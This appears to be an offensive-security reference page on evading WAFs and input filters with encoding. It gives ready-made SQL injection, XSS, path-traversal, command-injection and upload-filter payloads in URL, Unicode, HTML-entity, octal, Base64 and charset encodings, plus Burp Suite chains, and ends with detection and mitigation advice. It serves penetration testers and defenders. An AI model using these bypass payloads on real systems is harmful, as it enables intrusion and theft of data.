# Encoding-Based WAF and Filter Bypass

> **OWASP Mapping:** N/A -- Cross-cutting concern
> **OWASP Top 10:** N/A
> **CWE:** CWE-838 (Inappropriate Encoding for Output Context)
> **Detection Risk:** Medium
> **Impact Risk:** Medium

---

## Strategic Overview

Encoding-based bypasses exploit the gap between how a WAF or input filter interprets encoded data and how the backend application or browser decodes it. WAFs typically inspect the raw request for known attack patterns, but if a payload is encoded in a way the WAF does not normalize before inspection, the malicious content passes through undetected. The backend application or rendering engine then decodes the payload, executing the attack.

This technique is foundational to virtually all WAF bypass strategies. Most advanced bypasses combine encoding with payload mutation and protocol-level tricks for maximum effectiveness. Understanding encoding layers and where decoding occurs in the request processing pipeline is essential for successful bypass.

---

## Technical Deep-Dive

### URL Encoding (Percent Encoding)

The most basic encoding technique. Characters are represented as `%HH` where HH is the hex value.

**Common URL-encoded characters:**

| Character | URL Encoded | Usage Context |
|-----------|------------|---------------|
| `'` | `%27` | SQLi single quote |
| `"` | `%22` | SQLi/XSS double quote |
| `<` | `%3C` | XSS opening tag |
| `>` | `%3E` | XSS closing tag |
| `/` | `%2F` | Path traversal |
| `\` | `%5C` | Windows path traversal |
| ` ` | `%20` or `+` | Whitespace in payloads |
| `=` | `%3D` | SQL comparison |
| `(` | `%28` | Function calls |
| `)` | `%29` | Function calls |
| `;` | `%3B` | Statement termination |
| `|` | `%7C` | Command chaining |
| `&` | `%26` | Command chaining |

**Example -- SQLi bypass:**

```
# Blocked:
GET /search?id=1' OR 1=1--

# URL encoded:
GET /search?id=1%27%20OR%201%3D1--

# Selectively encoded (only the suspicious characters):
GET /search?id=1%27 OR 1=1--
```

### Double URL Encoding

When the WAF decodes URL encoding once but the backend decodes it twice, double encoding can bypass the WAF. The first decode produces a still-encoded string; the second decode produces the payload.

```
Character -> Single encode -> Double encode
'         -> %27           -> %2527
<         -> %3C           -> %253C
/         -> %2F           -> %252F
\         -> %5C           -> %255C
"         -> %22           -> %2522
```

**Example -- Path traversal with double encoding:**

```
# Single encoded (blocked):
GET /file?path=%2e%2e%2f%2e%2e%2fetc%2fpasswd

# Double encoded (may bypass):
GET /file?path=%252e%252e%252f%252e%252e%252fetc%252fpasswd
```

**Example -- XSS with double encoding:**

```
# Single encoded (blocked):
GET /search?q=%3Cscript%3Ealert(1)%3C/script%3E

# Double encoded:
GET /search?q=%253Cscript%253Ealert(1)%253C%252Fscript%253E
```

### Unicode and UTF-8 Encoding

#### Overlong UTF-8 Encoding

UTF-8 allows multiple byte representations for the same character. WAFs that check for specific byte sequences may miss overlong encodings.

```
Character  Standard UTF-8  Overlong 2-byte  Overlong 3-byte
/          0x2F            %C0%AF           %E0%80%AF
.          0x2E            %C0%AE           %E0%80%AE
\          0x5C            %C1%9C           %E0%81%9C
'          0x27            %C0%A7           %E0%80%A7
<          0x3C            %C0%BC           %E0%80%BC
```

**Example -- Path traversal with overlong encoding:**

```
GET /file?path=%C0%AE%C0%AE%C0%AF%C0%AE%C0%AE%C0%AFetc%C0%AFpasswd
```

#### Unicode Normalization Bypass

Some applications normalize Unicode characters to their ASCII equivalents after the WAF inspection:

```
# Fullwidth characters (U+FF01 to U+FF5E map to ASCII 0x21-0x7E):
' -> %EF%BC%87 (fullwidth apostrophe)
< -> %EF%BC%9C (fullwidth less-than)
> -> %EF%BC%9E (fullwidth greater-than)
/ -> %EF%BC%8F (fullwidth solidus)

# Example XSS with fullwidth:
%EF%BC%9Cscript%EF%BC%9Ealert(1)%EF%BC%9C/script%EF%BC%9E
```

### HTML Entity Encoding

Useful in contexts where the payload is rendered as HTML:

```
# Named entities:
< = &lt;
> = &gt;
' = &apos;  or &#39;
" = &quot;
& = &amp;

# Decimal entities:
< = &#60;
> = &#62;
' = &#39;
" = &#34;

# Hex entities:
< = &#x3C;
> = &#x3E;
' = &#x27;
" = &#x22;

# Padded entities (leading zeros):
< = &#0060;  or  &#00060;
< = &#x003C; or  &#x0003C;
```

**Example -- XSS with HTML entities in event handlers:**

```html
<!-- WAF may not decode HTML entities inside attributes -->
<img src=x onerror="&#97;&#108;&#101;&#114;&#116;&#40;&#49;&#41;">
<img src=x onerror="&#x61;&#x6C;&#x65;&#x72;&#x74;&#x28;&#x31;&#x29;">
```

### Hex Encoding

Direct hex representation used in various contexts:

```
# SQL hex strings (MySQL):
SELECT * FROM users WHERE name = 0x61646D696E  -- 'admin' in hex

# JavaScript hex escape:
\x3Cscript\x3Ealert(1)\x3C/script\x3E

# CSS hex escape:
\3C script \3E    /* <script> */
```

**Example -- SQLi with hex literals:**

```sql
# Instead of string comparison:
SELECT * FROM users WHERE username = 'admin'

# Hex bypass:
SELECT * FROM users WHERE username = 0x61646D696E
```

### Octal Encoding

Primarily useful for command injection on Unix systems:

```bash
# /etc/passwd in octal:
$'\057\145\164\143\057\160\141\163\163\167\144'

# cat in octal:
$'\143\141\164'

# Combined:
$'\143\141\164' $'\057\145\164\143\057\160\141\163\163\167\144'
```

**Perl/Python octal in strings:**

```
\057 = /
\145 = e
\164 = t
\143 = c
```

### Base64 Encoding

Some applications accept Base64-encoded input in specific parameters or headers:

```bash
# Payload: <script>alert(1)</script>
# Base64: PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==

# If the application decodes a parameter from Base64:
GET /page?data=PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==

# In Authorization headers:
Authorization: Basic YWRtaW46JyBPUiAxPTEtLQ==
# Decodes to: admin:' OR 1=1--
```

### Character Set Manipulation

Changing the character encoding can confuse WAFs that only parse UTF-8 or ASCII:

```
# IBM037 (EBCDIC) encoding:
Content-Type: application/x-www-form-urlencoded; charset=ibm037

# The payload is encoded in EBCDIC before sending
# WAF sees gibberish; backend decodes EBCDIC to ASCII

# UTF-7 encoding:
Content-Type: text/html; charset=UTF-7
+ADw-script+AD4-alert(1)+ADw-/script+AD4-

# UTF-16 encoding:
Content-Type: application/x-www-form-urlencoded; charset=utf-16
```

**IBM037 encoding example (Python):**

```python
import urllib.parse

def encode_ibm037(payload):
    return urllib.parse.quote(payload.encode('ibm037'), safe='')

# 'admin' OR 1=1-- in IBM037:
payload = "admin' OR 1=1--"
encoded = encode_ibm037(payload)
# Send with charset=ibm037 header
```

### Case Variation

Simple but sometimes effective against naive regex-based filters:

```sql
# SQL keywords with case mixing:
SeLeCt * FrOm users WhErE id = 1
uNiOn SeLeCt 1,2,3,4

# XSS with case mixing:
<ScRiPt>alert(1)</ScRiPt>
<IMG SRC=x OnErRoR=alert(1)>
```

### Null Byte Injection

The null byte (`%00`) can terminate string processing in some languages (C, PHP < 5.3.4):

```
# File inclusion bypass:
GET /page?file=../../etc/passwd%00.jpg

# Extension filter bypass:
GET /upload?name=shell.php%00.jpg

# WAF bypass (null byte may terminate WAF regex matching):
GET /search?q=%00<script>alert(1)</script>
```

### Backslash vs Forward Slash

Windows-based backends may accept backslashes where filters only check forward slashes:

```
# Linux path traversal (commonly filtered):
../../../../etc/passwd

# Windows path traversal with backslashes:
..\..\..\..\windows\system32\config\sam

# Mixed slashes:
..\/..\/etc/passwd
..\/../etc/passwd
```

### Encoding Quick-Reference Table

| Technique | Payload | Encoded Form | Best Against |
|-----------|---------|-------------|-------------|
| URL encode | `' OR 1=1` | `%27%20OR%201%3D1` | Basic filters |
| Double URL | `<script>` | `%253Cscript%253E` | Single-decode WAFs |
| Overlong UTF-8 | `/` | `%C0%AF` | Byte-matching WAFs |
| HTML decimal | `<` | `&#60;` | XSS filters |
| HTML hex | `<` | `&#x3C;` | XSS filters |
| Fullwidth Unicode | `<` | `%EF%BC%9C` | ASCII-only WAFs |
| Hex literal | `admin` | `0x61646D696E` | SQLi keyword filters |
| Octal | `/etc/passwd` | `$'\057\145\164\143\057\160\141\163\163\167\144'` | Command filters |
| UTF-7 | `<script>` | `+ADw-script+AD4-` | Charset-unaware WAFs |
| IBM037 | varies | EBCDIC bytes | Charset-unaware WAFs |
| Null byte | `shell.php` | `shell.php%00.jpg` | Extension filters |
| Case mixing | `SELECT` | `SeLeCt` | Case-sensitive regex |

### Burp Suite Encoding Workflow

**Hackvertor Extension:**

Hackvertor enables encoding chains directly in Burp requests:

```
# In Repeater, wrap payload with Hackvertor tags:
<@urlencode><@urlencode>' OR 1=1--<@/urlencode><@/urlencode>

# Chain multiple encodings:
<@base64><@urlencode><script>alert(1)</script><@/urlencode><@/base64>

# HTML entity encode:
<@html_entities>"><script>alert(1)</script><@/html_entities>
```

**Decoder Tab:**

1. Paste payload into Decoder
2. Select encoding type (URL, HTML, Base64, Hex, etc.)
3. Chain multiple encode/decode operations
4. Copy the final encoded result to Repeater

**Intruder with Encoding:**

1. Set payload positions around the injection point
2. In Payload Processing, add encoding rules:
   - Add rule: "Encode" -> "URL-encode all characters"
   - Add rule: "Encode" -> "Base64-encode"
3. Stack multiple processing rules for encoding chains

---

## Detection & Mitigation Awareness

**Detection indicators:**

- Unusual percent-encoded sequences in requests (especially double-encoded or overlong UTF-8)
- Charset parameters that differ from the application's expected encoding
- High entropy in URL parameters suggesting encoded payloads
- Null bytes in request parameters
- Requests with mixed encoding schemes

**Effective mitigations:**

- Canonicalize (fully decode) all input before WAF inspection
- Reject requests with overlong UTF-8 sequences
- Enforce a single character encoding (reject unexpected charset values)
- Decode recursively until no more decoding is possible, then inspect
- Apply encoding-aware regex patterns in WAF rules

---

## Cross-References

- [SQL Injection](../06-injection-attacks/sql-injection.md) -- SQLi payloads that benefit from encoding bypass
- [Reflected XSS](../07-client-side-attacks/xss-reflected.md) -- XSS payloads that use encoding to bypass filters
- [WAF Identification](waf-identification.md) -- Identify the WAF before selecting encoding strategy
- [Payload Mutation](payload-mutation.md) -- Combine encoding with payload mutation for layered bypass
- [Filter Circumvention](filter-circumvention.md) -- Protocol-level bypasses that complement encoding

---

## References

- CWE-838: https://cwe.mitre.org/data/definitions/838.html
- Hackvertor Burp Extension: https://portswigger.net/bappstore/65033cbd2c344fb2b6deb21cd42c033d
- Unicode Security Guide: https://unicode.org/reports/tr36/
- OWASP Encoding Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html
- RFC 3629 (UTF-8): https://www.rfc-editor.org/rfc/rfc3629
